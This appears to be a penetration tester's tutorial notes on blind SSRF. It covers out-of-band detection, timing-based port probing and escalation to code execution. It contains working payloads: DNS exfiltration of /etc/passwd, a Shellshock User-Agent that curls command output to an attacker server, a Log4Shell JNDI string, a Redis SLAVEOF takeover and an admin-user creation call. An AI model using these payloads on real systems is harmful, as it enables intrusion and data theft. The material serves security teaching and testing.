# Blind SSRF Vulnerabilities

## Introduction to Blind SSRF Vulnerabilities

Blind SSRF — the server makes the request, but I never see the response. There's no output in the HTTP response to tell me what the server fetched.

This makes it harder to exploit but not impossible. Detection relies on out-of-band callbacks. Exploitation requires chaining with other vulnerabilities or using response timing/error differences.

### Why blind SSRF still matters

- Can confirm internal network topology via timing/errors
- Can trigger requests to cloud metadata even without seeing the response (if I can exfiltrate via a second channel)
- Can interact with internal services that perform actions (Redis writes, internal API calls)
- Often chainable to RCE via Shellshock, log4shell, or other vulnerabilities in internal services

---

## Discovering Blind SSRF Vulnerabilities

### Out-of-band detection with Burp Collaborator

```
1. Burp → Burp Collaborator client → Copy to clipboard
   Gets: xxxxxxxx.burpcollaborator.net

2. Inject into any URL parameter:
   ?url=http://xxxxxxxx.burpcollaborator.net
   ?webhook=http://xxxxxxxx.burpcollaborator.net
   ?import=http://xxxxxxxx.burpcollaborator.net

3. Send the request

4. Burp Collaborator → Poll now
   → Check for DNS and HTTP interactions
```

Even a DNS lookup (without an HTTP request) confirms the server is resolving my domain — which means I have a code execution point in the URL handling.

### HTTP headers as SSRF vectors

```
Referer: http://xxxxxxxx.burpcollaborator.net
X-Forwarded-For: xxxxxxxx.burpcollaborator.net
True-Client-IP: xxxxxxxx.burpcollaborator.net
X-Originating-IP: xxxxxxxx.burpcollaborator.net
```

Some apps log or process these headers and make requests to the contained URLs/domains.

---

## Exploiting Blind SSRF Vulnerabilities

### Confirming internal access via timing

```
# Compare response time for open vs closed internal ports
?url=http://10.0.0.1:80/    # fast response → port is open
?url=http://10.0.0.1:81/    # timeout → port closed/filtered
```

### Triggering actions without seeing the response

Even without response output, I can interact with internal services that perform actions:

```
# Redis — write a cron job (if Redis has no auth)
?url=http://127.0.0.1:6379/
# Payload via Redis protocol:
# SLAVEOF MY_IP 6379  → makes the Redis slave of my server → can read all data

# Internal admin API
?url=http://10.0.0.5:8080/admin/create-user?username=attacker&role=admin
# If the action happens without needing the response — done
```

### Blind SSRF to extract data via DNS

```bash
# If I can trigger a shell command via SSRF → blind RCE path
# Use DNS to exfiltrate:
?url=http://internal-api/exec?cmd=nslookup+$(cat+/etc/passwd|base64).collaborator.net
```

---

## Escalating Blind SSRF to a Remote Code Execution (RCE)

### Via Shellshock (CVE-2014-6271)

If an internal service runs an old CGI-enabled Apache with bash:

```bash
# SSRF target: internal server with Shellshock-vulnerable CGI
?url=http://internal-server/cgi-bin/test.cgi
# With header:
User-Agent: () { :; }; /bin/bash -c 'curl http://MY_SERVER/?output=$(whoami)'
```

### Via Log4Shell (CVE-2021-44228)

If an internal service uses Log4j 2.x and logs the URL or User-Agent:

```
?url=http://internal-service/page
User-Agent: ${jndi:ldap://MY_LDAP_SERVER/exploit}
```

The SSRF triggers the request to the internal service. If Log4j logs the User-Agent, the JNDI lookup fires — RCE on the internal service.

### Via internal services with known RCE

```bash
# Redis with exposed port → write cron job
# Python pickle deserialization endpoints
# Jenkins at internal:8080 → /script endpoint → Groovy RCE
# Jupyter Notebooks at internal:8888 → execute arbitrary code
```

The pattern: blind SSRF confirms internal access → identify the internal service → exploit a known vulnerability in that service.

---


_@kayShahbaaz (kayn0x)_
